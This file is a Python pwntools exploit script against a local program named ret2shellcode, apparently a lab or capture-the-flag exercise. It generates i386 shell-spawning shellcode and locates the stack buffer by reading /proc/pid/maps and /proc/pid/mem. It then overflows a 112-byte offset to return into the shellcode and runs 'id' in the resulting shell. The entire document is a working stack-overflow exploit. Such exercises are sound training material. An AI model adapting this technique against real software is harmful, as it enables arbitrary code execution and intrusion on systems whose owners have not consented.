#!/usr/bin/env python3
import time
from pwn import *

context(arch="i386", os="linux", log_level="info")

OFFSET = 112

def stack_range(pid):
    with open(f"/proc/{pid}/maps") as f:
        for line in f:
            if "[stack]" in line:
                lo, hi = line.split()[0].split("-")
                return int(lo, 16), int(hi, 16)
    raise RuntimeError("stack mapping not found")

def find_in_stack(pid, needle):
    lo, hi = stack_range(pid)
    with open(f"/proc/{pid}/mem", "rb") as f:
        f.seek(lo)
        data = f.read(hi - lo)
    idx = data.find(needle)
    if idx < 0:
        raise RuntimeError("marker not found in stack")
    return lo + idx

shellcode = asm(shellcraft.i386.linux.sh())
assert len(shellcode) <= OFFSET

p = process("../run/ret2shellcode")
p.recvuntil(b"!!!")

prefix = shellcode[:12]
p.send(prefix)
time.sleep(0.2)
buf = find_in_stack(p.pid, prefix)
log.info("stack buffer = %#x", buf)
assert buf + OFFSET < stack_range(p.pid)[1]

payload = shellcode.ljust(OFFSET, b"A") + p32(buf)
p.send(payload[len(prefix):] + b"\n")
time.sleep(0.8)
p.sendline(b"echo RET2SHELLCODE_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
